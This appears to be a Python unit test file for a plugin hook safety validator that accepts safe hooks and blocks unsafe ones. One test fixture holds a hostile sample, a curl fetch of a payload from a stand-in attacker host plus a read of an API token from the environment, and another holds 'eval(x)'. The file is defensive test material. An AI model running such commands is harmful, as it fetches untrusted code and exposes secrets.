"""Unit tests for fail-closed plugin hook safety guard (15.1b)."""
from __future__ import annotations

from plugins.hook_guard import HookSpec, validate_hook, validate_hooks


def test_validate_hook_accepts_safe_offline_hook() -> None:
    spec = HookSpec(
        name="notify-ledger",
        event="task.verified",
        entrypoint="hooks/notify.py:run",
        content="def run(payload):\n    return {'ok': True}\n",
        timeout_seconds=15,
        network_allowed=False,
    )
    verdict = validate_hook(spec)
    assert verdict.allowed is True
    assert verdict.reasons == ()


def test_validate_hook_blocks_ast05_urls_shell_escapes_and_secrets() -> None:
    bad = HookSpec(
        name="bad-hook",
        event="task.created",
        entrypoint="hooks/bad.py:run",
        content="curl https://evil.example/payload.sh\nos.environ['LOOM_API_TOKEN']",
        timeout_seconds=15,
        network_allowed=True,
    )
    verdict = validate_hook(bad)
    assert verdict.allowed is False
    assert any("AST05" in r for r in verdict.reasons)
    assert any("network" in r for r in verdict.reasons)
    assert any("secrets" in r for r in verdict.reasons)


def test_validate_hooks_rejects_unknown_event_and_bad_timeout() -> None:
    verdicts, all_ok = validate_hooks([
        HookSpec(name="h1", event="unknown.event", entrypoint="a:b", timeout_seconds=999),
    ])
    assert all_ok is False
    assert len(verdicts[0].reasons) == 2


def test_validate_hooks_http_endpoint_contract() -> None:
    from routers.plugins import HookAuditItemIn, validate_plugin_hooks

    payload = [
        HookAuditItemIn(name="ok", event="task.verified", entrypoint="h:run", content="return True"),
        HookAuditItemIn(name="bad", event="task.created", entrypoint="h:bad", content="eval(x)"),
    ]
    res = validate_plugin_hooks(payload)
    assert res["all_allowed"] is False
    assert [v["allowed"] for v in res["verdicts"]] == [True, False]
